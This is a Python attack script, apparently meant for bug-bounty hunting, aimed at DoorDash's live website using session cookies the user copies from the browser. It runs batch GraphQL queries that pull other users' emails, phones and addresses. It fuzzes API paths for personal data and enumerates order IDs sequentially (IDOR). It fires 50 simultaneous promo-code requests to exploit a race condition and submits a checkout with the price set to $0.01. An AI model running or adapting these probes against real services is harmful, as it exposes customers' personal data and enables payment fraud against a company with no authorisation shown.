"""
🔥 DOORDASH ULTIMATE SECURITY TESTING 🔥
Todas las técnicas elite combinadas
"""

import requests
import json
import asyncio
import aiohttp
from concurrent.futures import ThreadPoolExecutor
import time

class DoorDashUltimateTesting:
    """Testing completo de DoorDash"""
    
    def __init__(self):
        self.base_url = "https://www.doordash.com"
        self.findings = []
        
        # Obtener cookies del navegador manualmente
        print("\n🍪 EXTRACCIÓN DE COOKIES")
        print("="*70)
        print("\n📌 INSTRUCCIONES:")
        print("1. Abre DevTools en Chrome (F12)")
        print("2. Ve a Application → Cookies → https://www.doordash.com")
        print("3. Busca cookies importantes:")
        print("   - session")
        print("   - auth_token")
        print("   - cualquier cookie con 'auth' o 'token'")
        print("\n4. Por cada cookie importante, pega:")
        print("   nombre=valor")
        print("\n5. Cuando termines, escribe 'done'")
        print("="*70)
        
        self.cookies = {}
        
        while True:
            user_input = input("\n👤 Cookie (o 'done'): ").strip()
            
            if user_input.lower() == 'done':
                break
            
            if '=' in user_input:
                parts = user_input.split('=', 1)
                name = parts[0].strip()
                value = parts[1].strip()
                self.cookies[name] = value
                print(f"  ✓ Cookie guardada: {name}")
        
        print(f"\n✅ {len(self.cookies)} cookies capturadas")
        
        self.session = requests.Session()
        self.session.cookies.update(self.cookies)
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'application/json',
        })
    
    def test_1_graphql_idor_batch(self):
        """TEST 1: GraphQL Batch Queries para IDOR"""
        print("\n" + "="*70)
        print("🎯 TEST 1: GRAPHQL BATCH IDOR")
        print("="*70)
        
        print("\n[*] Intentando batch query en GraphQL...")
        
        # Query para obtener múltiples users
        batch_query = {
            "query": """
            query {
                user1: getUser(id: 1) { email, phone, address }
                user2: getUser(id: 2) { email, phone, address }
                user3: getUser(id: 3) { email, phone, address }
                user4: getUser(id: 4) { email, phone, address }
                user5: getUser(id: 5) { email, phone, address }
            }
            """
        }
        
        try:
            response = self.session.post(
                f"{self.base_url}/graphql",
                json=batch_query,
                timeout=10
            )
            
            print(f"  Status: {response.status_code}")
            
            if response.status_code == 200:
                data = response.json()
                print(f"  🚨 Respuesta: {str(data)[:200]}")
                
                if 'data' in data:
                    print(f"  ⚠️  POSIBLE IDOR!")
                    self.findings.append({
                        'type': 'GraphQL Batch IDOR',
                        'severity': 'CRITICAL',
                        'endpoint': '/graphql'
                    })
        
        except Exception as e:
            print(f"  ✗ {str(e)[:100]}")
    
    def test_2_api_fuzzing(self):
        """TEST 2: API Endpoint Fuzzing"""
        print("\n" + "="*70)
        print("🔍 TEST 2: API FUZZING MASIVO")
        print("="*70)
        
        endpoints = [
            '/api/v1/me',
            '/api/v1/user',
            '/api/v1/profile',
            '/api/v1/orders',
            '/api/v1/addresses',
            '/api/v1/payment_methods',
            '/api/v1/wallet',
            '/api/v1/credits',
            '/api/v1/promos',
            '/api/v2/consumer/me',
            '/api/v2/consumer/orders',
            '/api/v2/consumer/addresses',
            '/api/v3/orders',
        ]
        
        for endpoint in endpoints:
            url = f"{self.base_url}{endpoint}"
            print(f"\n  Testing: {endpoint}")
            
            try:
                response = self.session.get(url, timeout=10)
                
                if response.status_code == 200:
                    print(f"    ✓ 200 - Datos accesibles!")
                    
                    try:
                        data = response.json()
                        print(f"    → {str(data)[:150]}")
                        
                        # Buscar PII
                        if any(key in str(data).lower() for key in ['email', 'phone', 'address', 'credit_card']):
                            print(f"    🚨 PII encontrado!")
                            self.findings.append({
                                'type': 'PII Exposure',
                                'severity': 'HIGH',
                                'endpoint': endpoint
                            })
                    except:
                        pass
                
                elif response.status_code == 401:
                    print(f"    ✗ 401 - Autenticación inválida")
                elif response.status_code == 403:
                    print(f"    ✗ 403 - Forbidden")
                else:
                    print(f"    ? {response.status_code}")
                
                time.sleep(0.3)
            
            except Exception as e:
                print(f"    ✗ Error: {str(e)[:50]}")
    
    def test_3_idor_sequential(self):
        """TEST 3: IDOR Secuencial en Orders"""
        print("\n" + "="*70)
        print("🔑 TEST 3: IDOR EN ORDERS")
        print("="*70)
        
        print("\n[*] Intentando acceder a órdenes secuenciales...")
        
        # Probar IDs del 1 al 100
        base_ids = list(range(1, 101))
        
        for order_id in base_ids[:20]:  # Solo primeros 20 para no spammear
            url = f"{self.base_url}/api/v1/orders/{order_id}"
            
            try:
                response = self.session.get(url, timeout=5)
                
                if response.status_code == 200:
                    print(f"  🚨 Order {order_id}: ACCESIBLE!")
                    
                    self.findings.append({
                        'type': 'IDOR - Orders',
                        'severity': 'CRITICAL',
                        'order_id': order_id
                    })
                
                time.sleep(0.2)
            
            except:
                pass
        
        print(f"\n  ✓ {20} IDs probados")
    
    async def test_4_race_condition_async(self):
        """TEST 4: Race Condition en Promo Codes"""
        print("\n" + "="*70)
        print("🏃 TEST 4: RACE CONDITIONS")
        print("="*70)
        
        print("\n[*] Testing race condition en promo codes...")
        print("    (50 requests simultáneos con mismo código)")
        
        promo_code = "WELCOME"  # Código de prueba
        
        async def apply_promo():
            async with aiohttp.ClientSession() as session:
                try:
                    async with session.post(
                        f"{self.base_url}/api/v1/promo/apply",
                        json={'code': promo_code},
                        cookies=self.cookies,
                        timeout=aiohttp.ClientTimeout(total=10)
                    ) as response:
                        return response.status
                except:
                    return None
        
        # 50 requests simultáneos
        tasks = [apply_promo() for _ in range(50)]
        
        try:
            results = await asyncio.gather(*tasks)
            successes = [r for r in results if r == 200]
            
            print(f"  → {len(successes)} aplicaciones exitosas")
            
            if len(successes) > 1:
                print(f"  🚨 RACE CONDITION DETECTADO!")
                self.findings.append({
                    'type': 'Race Condition - Promo Code',
                    'severity': 'CRITICAL',
                    'applications': len(successes)
                })
        
        except Exception as e:
            print(f"  ✗ Error: {str(e)[:100]}")
    
    def test_5_price_manipulation(self):
        """TEST 5: Price Manipulation"""
        print("\n" + "="*70)
        print("💰 TEST 5: PRICE MANIPULATION")
        print("="*70)
        
        print("\n[*] Testing modificación de precios...")
        
        # Payload con precio modificado
        malicious_payload = {
            "items": [
                {
                    "id": "test_item",
                    "quantity": 1,
                    "price": 0.01  # $0.01 en vez del precio real
                }
            ],
            "total": 0.01
        }
        
        try:
            response = self.session.post(
                f"{self.base_url}/api/v1/checkout",
                json=malicious_payload,
                timeout=10
            )
            
            print(f"  Status: {response.status_code}")
            
            if response.status_code == 200:
                print(f"  🚨 PRECIO ACEPTADO!")
                self.findings.append({
                    'type': 'Price Manipulation',
                    'severity': 'CRITICAL'
                })
            else:
                print(f"  ✓ Servidor rechazó precio modificado")
        
        except Exception as e:
            print(f"  ✗ {str(e)[:100]}")
    
    def run_all_tests(self):
        """Ejecutar TODOS los tests"""
        print("\n" + "="*70)
        print("🔥 DOORDASH ULTIMATE SECURITY TESTING 🔥")
        print("="*70)
        print("\nTesting autenticado con cookies del navegador")
        print("="*70)
        
        # Tests síncronos
        self.test_1_graphql_idor_batch()
        self.test_2_api_fuzzing()
        self.test_3_idor_sequential()
        self.test_5_price_manipulation()
        
        # Test asíncrono
        print("\n[*] Ejecutando test de race conditions...")
        asyncio.run(self.test_4_race_condition_async())
        
        # RESUMEN
        print("\n" + "="*70)
        print("📊 RESUMEN FINAL")
        print("="*70)
        
        if self.findings:
            print(f"\n🎯 {len(self.findings)} VULNERABILIDADES ENCONTRADAS:\n")
            
            for i, finding in enumerate(self.findings, 1):
                print(f"[{i}] {finding['type']}")
                print(f"    Severity: {finding['severity']}")
                for key, value in finding.items():
                    if key not in ['type', 'severity']:
                        print(f"    {key}: {value}")
                print()
            
            # Guardar
            with open('doordash_vulnerabilities_found.json', 'w') as f:
                json.dump(self.findings, f, indent=2)
            
            print(f"💾 Guardado en: doordash_vulnerabilities_found.json")
            print(f"\n🚀 NEXT STEP: Reportar en HackerOne")
        
        else:
            print(f"\n✓ No se encontraron vulnerabilidades explotables")
            print(f"  DoorDash tiene seguridad muy robusta")
        
        print("\n" + "="*70)


def main():
    tester = DoorDashUltimateTesting()
    tester.run_all_tests()


if __name__ == "__main__":
    main()
